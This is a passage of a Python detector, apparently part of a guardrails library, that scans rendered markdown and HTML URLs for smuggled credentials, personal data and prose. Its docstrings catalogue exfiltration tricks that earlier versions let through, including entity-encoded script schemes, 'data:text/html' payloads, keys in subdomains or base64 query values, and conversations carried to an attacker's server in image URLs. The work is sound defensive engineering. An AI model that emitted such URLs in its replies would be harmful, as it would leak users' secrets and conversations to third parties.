      and not the nearest one to the attribute, because a regex reports the
      leftmost match and ``<img <img src=x>`` was one match starting at the
      first ``<img``;
    - an attribute whose owner begins before the end of the previous accepted
      match is skipped, because ``finditer`` resumes at that end and never
      reports overlapping matches;
    - a ``>`` anywhere between the opener and the attribute ends the tag, which
      is all ``[^>]*`` ever said, quoted attribute values included:
      ``<img alt="a>b" src=x>`` reported nothing then and reports nothing now.
    """
    opens: list[int] = []
    ends: list[int] = []
    for match in opener.finditer(content):
        opens.append(match.start())
        ends.append(match.end())

    reported: list[tuple[int, re.Match[str]]] = []
    resume = 0
    for attribute_match in attribute.finditer(content):
        at = attribute_match.start()
        seen = bisect_left(closes, at)
        last_close = closes[seen - 1] if seen else -1
        # An opener owns this attribute when nothing closed its tag in between,
        # so its own end has to lie after the last `>` before the attribute.
        # `ends` rises with `opens`, so the qualifying openers are a suffix and
        # the earliest of them is one bisect.
        index = max(bisect_right(ends, last_close), bisect_left(opens, resume))
        if index >= len(opens) or ends[index] > at:
            continue
        reported.append((opens[index], attribute_match))
        resume = attribute_match.end()
    return reported


def _targets(content: str) -> list[_Target]:
    """Every URL the content offers a renderer, each with the span to redact.

    Discovery order is markdown, then HTML attributes, then reference
    definitions, then bare URLs, and the last of those reports only what no
    earlier construct already covers. Without that suppression the URL inside
    ``[text](https://...)`` is found twice and reported twice, once over the
    construct and once over the URL, which is one finding and two spans in an
    audit record that claims each is a separate detection.
    """
    found: list[_Target] = []
    covered: list[tuple[int, int]] = []

    image_labels = _md_image_labels(content)

    for span, is_image, destination in _md_inline(content):
        url, _ = _strip_delimiters(destination.strip())
        if url:
            found.append(_Target(span, url, image=is_image, markdown=True))
        covered.append(span)

    closes = [match.start() for match in _HTML_CLOSE.finditer(content)]
    for opener, attribute, is_image in (
        (_HTML_OPEN_IMG, _HTML_SRC, True),
        (_HTML_OPEN_A, _HTML_HREF, False),
    ):
        for tag, match in _html_attributes(content, opener, attribute, closes):
            raw = match.group(1)
            start, end = match.span(1)
            if raw and raw[0] in "\"'":
                start, end = start + 1, end - 1
            url = content[start:end].strip()
            if url:
                found.append(_Target((start, end), url, image=is_image))
            covered.append((tag, match.end()))

    for match in _MD_REF_DEF.finditer(content):
        # The offset comes back FROM the function that stripped the delimiters,
        # rather than being derived from `url is not raw` (an identity test that
        # rests on a slice being a new object, which is not a promise the
        # function makes) or re-derived here from one of the two shapes it
        # strips (which reported a quoted URL's span one character to the left).
        url, offset = _strip_delimiters(match.group(2))
        start = match.start(2) + offset
        if url:
            found.append(
                _Target(
                    (start, start + len(url)),
                    url,
                    image=match.group(1).strip().lower() in image_labels,
                    markdown=True,
                )
            )
        covered.append(match.span())

    # `covered` is asked about once per bare URL, and asking it with a linear
    # scan made this pass O(bare urls x constructs): a megabyte of
    # `[a](b) http://x.example/ ` took 38 seconds against a published row of
    # 112 ms for a megabyte. Sorting by start and carrying the running furthest
    # end turns the question into one bisect, and it is the SAME question. An
    # interval containing [start, end] exists exactly when, among the intervals
    # that begin at or before `start`, one ends at or after `end`; the running
    # maximum over that prefix is the only one that has to be tested.
    covered.sort()
    opens_at = [low for low, _ in covered]
    furthest: list[int] = []
    reach = -1
    for _, high in covered:
        reach = max(reach, high)
        furthest.append(reach)

    for start, end in _bare_urls(content):
        prefix = bisect_right(opens_at, start)
        if prefix and end <= furthest[prefix - 1]:
            continue
        url = _trim_bare(content[start:end])
        if url:
            found.append(_Target((start, start + len(url)), url, image=False))

    return found


def _normalised_scheme(url: str) -> str:
    """The URL as the consumer resolves it: entities decoded, then junk removed.

    That order is the browser's. Entity references are resolved by the HTML
    parser, and the URL parser then strips ASCII whitespace and controls from
    what it is handed, so ``java&#115;cript:`` and ``java&Tab;script:`` both
    arrive at the same scheme. Doing it the other way round leaves ``&#9;``
    intact inside the scheme and reads as a hostname.
    """
    return _STRIPPED.sub("", unescape(url))


def _consumer_views(url: str) -> tuple[str, ...]:
    """The URL as written, and as the consumer resolves its entity references.

    BOTH, and every signal below runs over each of them, because neither view
    contains the other and choosing one loses findings in the direction not
    chosen.

    Resolving is what the consumer does: an HTML parser resolves an attribute
    before the URL parser is handed it, and CommonMark resolves a link
    destination the same way, which is the reason ``_normalised_scheme`` gives
    for unescaping before it reads a scheme. The raw string was all that
    ``_data_uri_payload`` and ``_url_parts`` were ever given, one line below the
    scheme test that unescapes, so ``dat&#97;:text/html,<script>`` was ALLOWED
    where ``data:text/html,<script>`` was denied, and ``p.png&#63;d=<payload>``
    had no query string here and a query string in every renderer.

    Testing only the resolved form loses the other direction: an ``&amp;``
    inside a payload is one component before resolution and two after it, and
    two short components can both sit under a prose floor the long one clears.

    One level, once, and over the URL rather than over what comes out of it.
    That is the same rule the payload decoders keep, for the same reason: a
    view nobody can reach is a span this library cannot justify.

    AND EACH OF THOSE WITH TAB, LF AND CR REMOVED, because the URL parser
    removes exactly those three from anywhere in the string before it reads
    it, so neither view above is the URL the browser requests once an HTML
    attribute holds one, raw or as ``&#10;``. A second review split a key, an
    SSN and an address that way, and put a newline inside every word of a
    sentence, and each was allowed. Only those three: a space is sent as
    ``%20`` and is what the prose test counts, and `_STRIPPED`, which removes
    every control and the space, is for the scheme alone. The last view is the
    one the browser requests, which is the one `_storage_signer` is asked of.
    """
    resolved = unescape(url)
    return tuple(
        dict.fromkeys((url, resolved, _URL_STRIPPED.sub("", url), _URL_STRIPPED.sub("", resolved)))
    )


# A backslash escape in a CommonMark destination: a backslash before one ASCII
# punctuation character, which the renderer replaces with the character.
_MARKDOWN_ESCAPE = re.compile(r"\\([!-/:-@\[-`{-~])")


def _markdown_views(url: str) -> tuple[str, ...]:
    """A markdown destination with its backslash escapes resolved, as the views above.

    CommonMark resolves ``\\-`` to ``-`` in a link or image destination before
    the browser is handed the URL, so ``?s=123\\-45\\-6789`` requests an SSN,
    and reading the backslashes as written hid it: a query keeps a backslash.
    Only an escape is resolved. A backslash before anything that is not ASCII
    punctuation is a backslash in the rendered URL too, and is still a path
    separator, which is the rule `_AUTHORITY_END` gives. An HTML attribute and
    a bare URL have no escape, so this is asked of a markdown destination only.
    These views come last, so the signer is asked of the URL the renderer
    resolves.
    """
    return _consumer_views(_MARKDOWN_ESCAPE.sub(r"\1", url))


@dataclass(frozen=True, slots=True)
class _Pieces:
    """One hierarchical URL taken apart, every part in the order it was written.

    ``fields`` is the query's keys and values interleaved, which is the order
    `_url_parts` has always reported. ``keys`` and ``pairs`` are the same
    strings apart, because the readers that came later need to know which is
    which: `_joined` and `_split_credential` read the values in sequence,
    `_signed` excuses a value and never a key, and `_storage_signer` asks which
    value a parameter of a given name holds. A key written with no ``=`` is in
    ``keys`` and in no pair. ``plus_values`` is every value that holds a ``+``,
    with the ``+`` as written, for `_decodes_to_data` alone.
    """

    userinfo: list[str]
    labels: list[str]
    segments: list[str]
    fields: list[str]
    keys: list[str]
    pairs: list[tuple[str, str]]
    plus_values: list[str]

    @property
    def values(self) -> list[str]:
        return [value for _, value in self.pairs]


def _url_pieces(url: str) -> _Pieces:
    """The authority, the path and the query of a URL, as the parts each carries.

    THE AUTHORITY IS READ, and until the review round that added this it was
    not: everything before the first ``/`` or ``?`` was cut off and thrown
    away, so a key written as a subdomain label, a sentence base32-encoded into
    one, and an address or a key in the userinfo all reached the attacker's
    resolver or server with nothing reported. A DNS lookup is a request, and it
    leaves before the image request does.

    Userinfo is whatever stands before the LAST ``@`` of the authority, which
    is the browser's rule, split once at its first ``:`` into a user and a
    password. The host is split into labels at ``.`` with a port dropped, and
    an IPv6 literal has no labels. One ``rpartition`` and two splits, so this
    is linear in the URL like everything else here.

    The authority ends at a backslash as well, and the path splits at one,
    because that is how a browser reads an http or https URL; the query does
    not, and `_AUTHORITY_END` says why.

    A ``+`` in a query key or value is a space, and it is turned into one HERE,
    before anything percent-decodes it, because that is form encoding and form
    encoding is a property of the query. `_url_decoded` used to do it after
    decoding and for every component, so ``%2B`` became a space as well and a
    path's literal ``+`` did too: an E.164 number lost its ``+``, and a
    standard base64 payload holding one, escaped the way every encoder escapes
    it, stopped decoding. Everything that reads a query value reads it from
    here, so nothing else applies the rule.

    WHERE THE AUTHORITY STARTS IS A POSITION, and it used to be the first
    ``://`` wherever that stood. Two addresses a browser sends to another site
    were read wrongly that way. ``//host/p.png`` has no ``://``, so its host
    was read as the first path segment, which is held to a prose floor a host
    label is not held to and is never split into a user and a password. And
    in ``//host/p.png?u=https://a.example/x&d=...`` the first ``://`` is inside
    a query value, so the authority became ``a.example`` and the payload after
    it became part of a path, where a ``+`` is not a space. ``https:/host/...``
    lost its query the same way.

    So ``://`` ends a scheme only when no ``/``, ``?`` or backslash stands
    before it, which is every place a scheme can be and no place inside a path
    or a query. That keeps a scheme the raw view cannot read as one,
    ``ht<TAB>tps://`` or ``ht&Tab;tps://``, where it was. Anywhere else the
    authority starts after `_BEFORE_AUTHORITY`, and nothing is cut at a
    separator further in.

    Either way every further slash and backslash before the authority is
    skipped, because a browser skips them for http and https:
    ``https:///host/p.png`` requests ``host``. Left on, they made the host the
    first path segment, and a sentence base32-encoded into a host label passed.
    """
    body = url.split("#", 1)[0]
    head, separator, tail = body.partition("://")
    if separator and _AUTHORITY_END.search(head) is None:
        after_scheme = tail.lstrip("/\\")
    else:
        after_scheme = _BEFORE_AUTHORITY.sub("", body, count=1)
    ends = _AUTHORITY_END.search(after_scheme)
    authority = after_scheme[: ends.start()] if ends is not None else after_scheme
    rest = after_scheme[ends.start() :] if ends is not None else ""

    credentials, at, host = authority.rpartition("@")
    userinfo = [part for part in credentials.split(":", 1) if part] if at else []
    labels = (
        []
        if host.startswith("[")
        else [label for label in host.partition(":")[0].split(".") if label]
    )

    path, _, query = rest.partition("?")
    segments = [segment for segment in _PATH_SEPARATOR.split(path) if segment]
    fields: list[str] = []
    keys: list[str] = []
    pairs: list[tuple[str, str]] = []
    for pair in query.replace("+", " ").split("&"):
        if not pair:
            continue
        key, sep, value = pair.partition("=")
        fields.append(key)
        keys.append(key)
        if sep:
            fields.append(value)
            pairs.append((key, value))
    plus_values = [
        value
        for _, sep, value in (pair.partition("=") for pair in query.split("&"))
        if sep and "+" in value
    ]
    return _Pieces(userinfo, labels, segments, fields, keys, pairs, plus_values)


def _url_parts(url: str) -> tuple[list[str], list[str]]:
    """Path segments and query keys and values of a hierarchical URL.

    Hand-rolled because ``urllib`` may not be imported here; see the module
    docstring. The fragment is not here: a browser never sends it, so an image
    request cannot carry it. A LINK is different, because the page it opens can
    read its own fragment, and `_fragment_fields` hands it to the link signal
    alone. The authority is not here either: `_url_pieces` reports it, and
    `_matches` reads its userinfo as components and its host labels through
    `_carries_data` and `_label_says`.
    """
    pieces = _url_pieces(url)
    return pieces.segments, pieces.fields


# A fragment is split on more than a query is, because single-page applications
# write routes into it: `#/settings/profile?tab=security`.
_FRAGMENT_SEPARATORS = re.compile(r"[&/?]")


def _fragment_fields(url: str) -> list[str]:
    """The fragment of a URL, as keys and values, for the link signal only.

    A link's destination page reads its own fragment, so a credential written
    there reaches whoever runs that page the moment it is opened. An image
    request never sends one, which is why the image signal does not read it.

    A ``+`` is a space here as it is in a query, before decoding, because the
    page reads its fragment's parameters the way a server reads a query's.
    """
    _, sep, fragment = url.partition("#")
    fields: list[str] = []
    if not sep:
        return fields
    for piece in _FRAGMENT_SEPARATORS.split(fragment.replace("+", " ")):
        if not piece:
            continue
        key, has_value, value = piece.partition("=")
        fields.append(key)
        if has_value:
            fields.append(value)
    return fields


# A query value that is one word or two: letters, and at most one space between
# two runs of them, once its escapes are undone.
_FEW_WORDS = re.compile(r"[^\W\d_]+(?: [^\W\d_]+)?")


def _joined(url: str) -> list[str]:
    """The query values of one or two words each, as one string.

    One word per query parameter is a sentence the receiving server reads back
    by joining them, and no single component is long enough to clear a prose
    floor: `?a=the&b=user&c=said...` allowed. Joined with spaces those values
    are offered to the prose test like any component.

    ONE OR TWO WORDS, and the bound is the prose test's own. `is_prose` refuses
    anything under three words, so a value of one or two words is exactly a
    value that test cannot read alone at any floor, and the join is where it
    gets read. The first cut of this took one-word values only, and two words
    per parameter, `?a=the+user&b=said+their...`, walked through it.

    NOT EVERY VALUE, and the version that joined every value cost six false
    positives, measured: a caption beside a width, a share intent beside its
    URL and a search query beside `hl=en` each cleared a floor together that
    none cleared alone. `url-0088` is that search link, a 135-character query
    one character under the link floor, and joining it to `hl=en` denies it.
    So a value of three words or more is read alone, against the floor, and
    THREE WORDS PER PARAMETER WITH EVERY VALUE UNDER THE FLOOR STILL PASSES.
    That is the residual of this rule and `corpora/NOTICE.md` names it.

    PATH SEGMENTS ARE NOT JOINED, and it was measured rather than assumed. The
    same join over segments read every blog cover image as prose:
    `/blog/2024/how-we-cut-our-build-times-in-half/cover.png` denied, because the
    slug's words and the spaces the join adds clear the prose test together.
    One word per path segment is therefore a disclosed miss, `url-0108`.
    """
    words = [
        value for value in _url_pieces(url).values if _FEW_WORDS.fullmatch(_url_decoded(value))
    ]
    return [" ".join(words)] if len(words) > 1 else []


def _url_decoded(component: str) -> str:
    """One URL component with its transport encoding undone, and nothing else.

    Percent-escapes are URL SYNTAX, not a payload encoding: undoing them is
    reading the URL, the way splitting on ``&`` is. The payload alphabets are
    tried on the result, which keeps the one-level rule where it belongs, on
    the payload. ``corpora/NOTICE.md`` names what that does not reach.

    A ``+`` is left as it is. Where it means a space, in a query, `_url_pieces`
    has already made it one, and ``%2B`` decodes here to the ``+`` it is.
    """
    decoded = decode(component, "percent")
    return decoded if decoded is not None else component


# A file extension at the end of a path segment. `<payload>.png` is the natural
# way to write an image path, and the extension is what stops the payload
# decoding: no alphabet here accepts a `.`.
_EXTENSION = re.compile(r"\.[A-Za-z0-9]{1,5}\Z")


def _transports(component: str) -> list[str]:
    """The component with its transport encoding undone, each way that is done."""
    stem = _EXTENSION.sub("", component)
    transports = [_url_decoded(component), build_view(component, True).text]
    if stem != component and stem:
        transports.append(_url_decoded(stem))
    return transports


def _decodings(component: str) -> list[str]:
    """What comes out of one base64, base32 or hex layer of this component.

    The subset of `_readings` that an encoder produced, kept apart because two
    tests may only be asked of it. A bare run of digits is a card number when
    it was hidden under an encoding and a photo id when it was not, and a host
    label that decodes to a sentence is a payload at any length where a caption
    in a query has to clear a floor. Rot13 is not here: it leaves digits where
    they were and a label has no spaces for it to turn into prose.
    """
    found: dict[str, None] = {}
    for plain in _transports(component):
        for encoding in ("base64", "base32", "hex"):
            text = decode(plain, encoding)
            if text is not None:
                found[text] = None
    return list(found)


def _readings(component: str) -> list[str]:
    """Every way this component could be read as text, at one payload level.

    Two transport readings, then each payload decoding of each. The first is
    `_url_decoded`, as before. The second is what a reader of the component
    sees, `jamjet_guardrails._normalise.normalise`: percent escapes undone one
    level, default-ignorable code points removed, every code point through NFKC.
    Every reading that is not ASCII is offered folded the same way as well.

    Both were needed, measured. A sentence in fullwidth letters, or with a
    zero-width space between every two letters, was not prose to `is_prose`,
    whose word pattern is ASCII. And `_url_decoded` refuses a percent run whose
    decoding is under 90% printable, which a zero-width space or an ideographic
    space between every word is, so the same sentence percent-encoded was never
    decoded at all. In both shapes a whole conversation rode out in an image
    URL with nothing reported, and the receiving server reads it back in one
    call. The fold is not an extra decoding level: it changes no character a
    reader can see, which is why the one-level rule on payloads still holds.
    """
    readings: dict[str, None] = {}
    for plain in _transports(component):
        readings[plain] = None
        for encoding in ("base64", "base32", "hex", "rot13"):
            text = decode(plain, encoding)
            if text is not None:
                readings[text] = None
    for reading in list(readings):
        if not reading.isascii():
            readings["".join(fold_character(c, True) for c in reading)] = None
    return list(readings)


def _data_uri_payload(url: str) -> bool:
    """Whether a ``data:`` URI is something other than what it declares itself.

    Three ways, and each is a lie of its own kind: a declared ``text/html`` is
    a document rendered from a link; active content is a script wherever it
    sits; and a declared raster image whose body is text is not an image at all.
    A declared image whose body is bytes this table does not recognise is left
    alone, because an unknown image format is an image and a signature list used
    as a requirement rather than as evidence would deny one.
    """
    match = _DATA_URI.match(url)
    if match is None:
        return False
    meta = match.group(1).strip().lower()
    body = match.group(2)
    media_type = meta.split(";")[0] or "text/plain"
    if media_type.startswith("text/html"):
        return True

    if ";base64" in meta:
        packed = "".join(body.split())
        try:
            raw = base64.b64decode(packed + "=" * (-len(packed) % 4), validate=False)
        except (binascii.Error, ValueError):
            raw = b""
    else:
        decoded = decode(body, "percent")
        raw = (decoded if decoded is not None else body).encode("utf-8", "replace")

    # errors="replace" rather than a strict decode: this test asks whether a
    # script is IN the body, and a body that is mostly binary with a `<script`
    # in it is still a body with a script in it.
    text = raw.decode("utf-8", "replace")
    if _SCRIPT_TAG.search(text) or _EVENT_HANDLER.search(text) or _JAVASCRIPT_URL.search(text):
        return True

    if media_type.startswith("image/") and media_type != "image/svg+xml":
        if raw.startswith(_IMAGE_SIGNATURES):
            return False
        try:
            raw.decode("utf-8")
        except UnicodeDecodeError:
            return False
        return bool(raw)
    return False


def _nested_redirect(components: list[str]) -> bool:
    """A component that base64- or hex-decodes to an absolute URL.

    Encoding an inner URL serves no transport purpose: a redirect target is
    percent-encoded by every framework that writes one, and percent-encoding is
    what the query syntax already provides. So a plain percent-encoded
    ``redirect_uri`` does NOT fire, which is what keeps every OAuth link in the
    corpus allowed, and that is a disclosed hole rather than an oversight.
    """
    for component in components:
        plain = _url_decoded(component)
        for encoding in ("base64", "hex"):
            text = decode(plain, encoding)
            if text is not None and _ABSOLUTE_URL.match(text):
                return True
    return False


# The personal data a LINK may not carry. A link that prefills an email address
# or a telephone number is an ordinary contact or sign-up link, so those two are
# left to `pii`; a link carrying a social security number or a grouped card
# number has no such reading. An image request carries any of the four, because
# nothing about drawing a picture needs any of them.
_LINK_IDENTIFIERS = frozenset({"US_SSN", "CREDIT_CARD"})
_IMAGE_IDENTIFIERS = frozenset(pii_type for pii_type, _ in _PII_PATTERNS)


# `secrets`' patterns by type, for the two places below that ask a question
# about one claim rather than about a whole string.
_SECRET_BY_TYPE: Mapping[str, re.Pattern[str]] = dict(_SECRET_PATTERNS)

# `sk-` and nothing but hex digits in one case behind it. `secrets` reads the
# tail of `desk-<32 hex>` and `task-<32 hex>` as a legacy OpenAI key, because
# `sk-` ends English words and a content hash is 32 characters of its body
# class. A real key body is drawn from 62 characters, so one that happens to be
# all lower-case hex has probability (16/62)^32, about one in 10^19: a body
# that is all hex is a digest, and saying so costs no key.
_DIGEST = re.compile(r"sk-(?:[0-9a-f]{32,}|[0-9A-F]{32,})")

# An AWS key id in either case. It is the one credential here that survives
# being lower-cased, because its alphabet has one case and the receiver puts it
# back with `upper()`; a GitHub or OpenAI body is mixed case and does not
# survive. `secrets` matches upper case only, so `akiaiosfodnn7example` allowed.
#
# Two conditions `secrets` does not set, and both are what make ignoring case
# affordable, since `asia` is an English word and `Caucasian`, `Eurasia` and
# `fantasia` all carry it. The body is the base32 alphabet, A to Z and 2 to 7:
# a key id of the current generation is base32, which is how an account number
# is read back out of one, so a year such as `2024` ends a run at its `0`. And
# the body carries at least one digit, which a uniformly random base32 body
# does with probability 1 - (26/32)^16, about 96%, and no run of plain letters
# does.
#
# What that costs, in this form only; a key id written whole in upper case is
# still `secrets`' own pattern and none of this applies to it. A lower-cased id
# with no digit in its body is a miss. So is one with a 0, 1, 8 or 9 in it:
# `AKIAI44QH8DHBEXAMPLE`, one of the two examples in Amazon's documentation,
# has an 8, and whether ids issued before the base32 generation carry those
# digits is not something this module can cite.
#
# And it denies a name written with no separators that has `asia` or `akia`
# ahead of sixteen letters or digits 2 to 7, one of them a digit:
# `asiatop5destinations.jpg` is a lower-cased temporary key id by every rule
# here. A hyphen, an underscore or a year inside the sixteen and it is allowed.
# No word boundary is asked for, because `secrets` records what one costs: a
# key lifted whole by one letter put in front of it.
_KEY_ID_ANY_CASE = re.compile(r"(?:AKIA|ASIA)(?=[A-Z2-7]{0,15}[2-7])[A-Z2-7]{16}", re.IGNORECASE)
_BASE32_BODY = re.compile(r"[A-Z2-7]+")

# The three OpenAI key forms that say what they are after the prefix. The
# fourth, `sk-` and a bare body, is the legacy one `_split_credential` leaves
# alone.
_OPENAI_SCOPED = re.compile(r"sk-(?:proj|svcacct|admin)-")

# An SSN written with dots. `pii` reads the hyphenated and the spaced forms and
# `123.45.6789` is neither. Held to the Social Security Administration's
# issuance rules, as `pii` holds the spaced form: no area 000, 666 or 900 to
# 999, no group 00, no serial 0000. A dotted digit group on either side turns
# it away, so four dotted groups are a version and not this.
_DOTTED_SSN = re.compile(
    r"(?<!\d)(?<!\d\.)(?!000|666|9\d\d)\d{3}\.(?!00)\d{2}\.(?!0000)\d{4}(?!\d)(?!\.\d)"
)

_NOT_DIGIT = re.compile(r"\D")


def _credential(reading: str) -> bool:
    """Whether this reading holds a credential, by `secrets`' patterns and two rules.

    `secrets`' claims, less a legacy OpenAI shape whose body is a digest, plus
    an AWS key id in either case. `_DIGEST` and `_KEY_ID_ANY_CASE` say what
    each rule is and what each one costs.
    """
    for secret_type, (start, end) in _credential_claims(reading):
        if secret_type == "OPENAI_KEY" and _DIGEST.fullmatch(reading, start, end):
            continue
        return True
    return _KEY_ID_ANY_CASE.search(reading) is not None


def _is_identifier(pii_type: str, reading: str, start: int, end: int) -> bool:
    """Whether one `pii` pattern match is the identifier it has the shape of.

    `pii` redacts on shape, and for a redactor that is the right way round. A
    URL is made of numbers that have those shapes, and denying a reply over a
    product code is not, so two types are held to a rule their issuer
    publishes:

    - **A grouped card number carries a valid Luhn check digit.** An order
      number or a gift code written `1234-5678-9012-3456` is grouped like a
      card and is not one. One code in ten passes Luhn by chance and still
      fires.
    - **A telephone number is a North American one.** The pattern is the
      NANP's ten-digit layout, and under that plan neither the area code nor
      the exchange begins with 0 or 1, so `sku-100-200-3000` is not a number
      anyone can dial. Nor is it one when it continues a dotted digit run:
      `2019.555.234.4567` is four groups, which is a version. `pii` turns away
      a hyphenated run that way and not a dotted one.

    What gets through: a card number with a wrong check digit and a telephone
    number nobody can dial, neither of which is the thing it resembles.
    """
    digits = _NOT_DIGIT.sub("", reading[start:end])
    if pii_type == "CREDIT_CARD":
        return _luhn(digits)
    if pii_type == "PHONE_NUMBER":
        national = digits[-10:]
        if int(national[0]) < 2 or int(national[3]) < 2:
            return False
        continues_before = start >= 2 and reading[start - 1] == "." and reading[start - 2].isdigit()
        continues_after = reading[end : end + 1] == "." and reading[end + 1 : end + 2].isdigit()
        return not (continues_before or continues_after)
    return True


def _personal(reading: str, identifiers: frozenset[str]) -> bool:
    """Whether this reading holds personal data of one of the given types.

    `_scan` and not `finditer`, for the reason `_spans._scan` gives and one
    more of this function's own: a match `_is_identifier` turns away must not
    hide an overlapping one it would have kept.
    """
    for pii_type, pattern in _PII_PATTERNS:
        if pii_type not in identifiers:
            continue
        for match in _scan(pattern, reading):
            if _is_identifier(pii_type, reading, match.start(), match.end()):
                return True
    return "US_SSN" in identifiers and _DOTTED_SSN.search(reading) is not None


def _decodes_to_data(components: list[str], identifiers: frozenset[str]) -> bool:
    """A query value that decodes, with its ``+`` read as a ``+``, to data.

    `_url_pieces` reads a raw ``+`` in a query as the space form encoding says
    it is, and that broke every standard base64 run holding one in two: a key,
    an SSN, an address and a card under base64 written with a raw ``+`` all
    allowed. The receiving server is the attacker's and reads the value however
    it was written, so the value is also decoded with the ``+`` kept. Only what
    comes out of a base64, base32 or hex layer is read, and only by the
    credential and personal-data tests: the value as written and the prose
    test still see a space, which `corpora/NOTICE.md` names.
    """
    cards = "CREDIT_CARD" in identifiers
    for component in components:
        for text in _decodings(component):
            if _credential(text) or _personal(text, identifiers):
                return True
            if cards and _contiguous_cards(text):
                return True
    return False


def _carries_data(components: list[str], identifiers: frozenset[str]) -> bool:
    """A component that reads, at one payload level, as a credential or as personal data.

    The prose test asks whether a component SAYS something. This asks whether
    it CARRIES something, and it is the half that was missing: a key, an SSN or
    an address in an image URL is one or two components long and reads as no
    sentence at all, so `![x](https://host/p.png?k=AKIA...)` and the same key
    base64-encoded both allowed. The credential patterns are `secrets`' own and
    the personal-data patterns are `pii`'s, applied to every reading of the
    component: as written, percent-decoded, as a reader sees it, and through
    one base64, base32, hex or rot13 layer. `_credential` and `_is_identifier`
    say where this check asks for more than the shape, and why.

    `pii`'s bare-digit card scan is applied to what comes OUT of a base64,
    base32 or hex layer and never to the component as written. A Luhn-valid
    run is one in twenty of the long numeric ids image CDNs put in every path,
    so reading the path that way would fire on ordinary photo URLs; a bare card
    number written plainly in a URL is still redacted by `pii` itself wherever
    it stands. Nobody base64-encodes a photo id, though, so a digit run that
    appears only once a layer is taken off is held to the scan, and
    `?c=<base64 of a card number>` no longer walks past because it has no
    separators to group it by. No entropy test, and the reason is the one
    `_decode` gives: signatures, digests, UUIDs and tokens are all
    high-entropy, and they are most of what an ordinary image URL carries.
    """
    cards = "CREDIT_CARD" in identifiers
    for component in components:
        for reading in _readings(component):
            if _credential(reading) or _personal(reading, identifiers):
                return True
        if cards and any(_contiguous_cards(text) for text in _decodings(component)):
            return True
    return False


# The credential scope of a presigned object URL, as a WHOLE query value read
# the way `_as_read` reads it. S3's, and Cloud Storage's in its current form:
#
#   <key id>/<yyyymmdd>/<region>/<service>/aws4_request
#   <address>/<yyyymmdd>/<region>/<service>/goog4_request
#
# The parameter that carries it is not consulted. The shape says everything
# its name would, and an attacker picks names.
_SCOPE_FIELDS = r"/\d{8}/[a-z0-9-]{1,32}/[a-z0-9-]{1,32}/"
_CREDENTIAL_SCOPE = re.compile(
    rf"(?:AKIA|ASIA)[0-9A-Z]{{16}}{_SCOPE_FIELDS}aws4_request"
    rf"|[\w.%+-]{{1,64}}@[\w.-]{{1,255}}{_SCOPE_FIELDS}goog4_request"
)

_PII_BY_TYPE: Mapping[str, re.Pattern[str]] = dict(_PII_PATTERNS)

_ASCII_DIGITS = re.compile(r"[0-9]{1,12}")


def _as_read(component: str) -> str:
    """One component as a reader sees it: `_transports`' second reading.

    It applies no ``+`` rule of its own: a query value arrives from
    `_url_pieces` with its ``+`` already a space, and anything else keeps it.

    The three shape tests below ask their question of this reading and not of
    `_url_decoded`, for a reason `_decode` already paid for once: that function
    refuses a percent run under the percent floor, so a scope written
    `<key id>%2F<date>%2F...` was a scope or not depending on a floor that has
    nothing to do with it. `tests/test_decode.py` holds the published row flat
    across that floor from 1 to a million, and the first cut of these tests
    bent it at 64.
    """
    return build_view(component, True).text


def _storage_signer(pieces: _Pieces) -> str | None:
    """The value naming who signed a Cloud Storage signed URL, where there is one.

    The older form of that URL is three query parameters and nothing else to
    know it by: ``GoogleAccessId`` holds the signing service account's address,
    ``Expires`` an epoch time and ``Signature`` the signature. So this is the
    one place in the module that reads parameter NAMES, and it asks for all of
    the shape there is: the three names exactly as the service spells them,
    digits in ``Expires``, something in ``Signature``, and a ``GoogleAccessId``
    that is one address and nothing more. Where a name is repeated the last one
    is the parameter, so a second address under the same name is read like any
    other value.

    No host is consulted and no domain is. Asking that the address end in the
    service-account domain would close most of what `_signed` admits this
    excuses, and it would be a host literal in a module whose rule is that
    there are none: `tests/test_url_exfiltration.py` holds that rule against
    the code, and the design names the first such constant, added to quiet a
    false positive, as the failure it guards against.
    """
    named = dict(pieces.pairs)
    signer = named.get("GoogleAccessId")
    if signer is None or not named.get("Signature"):
        return None
    if _ASCII_DIGITS.fullmatch(named.get("Expires", "")) is None:
        return None
    if _PII_BY_TYPE["EMAIL"].fullmatch(_as_read(signer)) is None:
        return None
    return signer


def _signed(value: str, signer: str | None, one_address: bool) -> list[str] | None:
    """What is left to read of a query value that is one signed-URL shape.

    ``None`` for every other value, which is then read whole like any
    component. For these three shapes the value is taken apart at its own
    delimiters and the PARTS are read instead, so the one hit that needed the
    shape whole is gone and nothing else is:

    - **A credential scope**, `_CREDENTIAL_SCOPE`, is split at its slashes and
      loses its first field when that is a key id. An access key id is the
      public half of a key pair, it is in every presigned URL by design, and
      `url-0128` is the image that was denied for it.
    - **The signer of a Cloud Storage signed URL**, which is the first field
      of a `goog4_request` scope or the value `_storage_signer` found, is
      split at its ``@``, so it is no longer an address to `pii`. It names a
      service account, which is a workload and not a person.
    - **A JWT**, exactly as `secrets` matches one and with nothing beside it in
      the value, is split at its dots, so it is no longer a JWT to `secrets`.
      Signed playback and thumbnail URLs carry their signature as
      ``?token=<JWT>``.

    This excuses a credential or personal-data HIT and never the prose test:
    the whole value is still offered to `_prose_component`, and so is every
    part. The parts go through `_carries_data` as well, so an address in a
    token's payload, a key in a scope's region field, a key written as a
    service account's name or a sentence in any of them still fires.

    WHAT STILL GETS THROUGH, because an exemption that approximates a set with
    a shape is a channel and these are three of them:

    - An attacker who writes a key id in scope form carries the id, though not
      the secret key that signs with it.
    - One who writes ``?GoogleAccessId=<address>&Expires=1&Signature=x``, or
      the address at the head of a `goog4_request` scope, carries that
      address, and nothing here can tell a person's from a service account's.
      This is the widest of the three: one address per URL, anybody's, for the
      price of two parameters or four fields. It was one per VALUE until a
      second review carried five in one URL, so ``one_address`` now says
      whether the whole URL holds a single distinct address in these shapes,
      as `_excused_address` reads them, and where it holds more no address is
      excused at all. The signer's own address repeated as another query value
      is the same address and passes; in the path, the userinfo or the host
      it is not excused anywhere.
    - One who writes a stolen JWT as a whole query value carries it, as long
      as its header and payload hold no personal data, credential or sentence.
      A session token and a playback token have the same shape.

    `secrets` still redacts the key id and the JWT wherever they stand, and
    `pii` the address, so a chain that runs them loses none of the three. This
    check alone no longer denies for them.

    What it does NOT excuse, each of which still fires: a bare key id as a
    value (the older S3 form, `AWSAccessKeyId=` beside `Signature=`, is nothing
    but that and two names), an address other than the signer's under any
    other name, an address without the other two parameters, a second
    distinct address in either shape, a JWT in
    a path segment, in a fragment or beside anything else in its value, and
    any of these under an encoding.
    """
    plain = _as_read(value)
    if _CREDENTIAL_SCOPE.fullmatch(plain):
        first, *fields = plain.split("/")
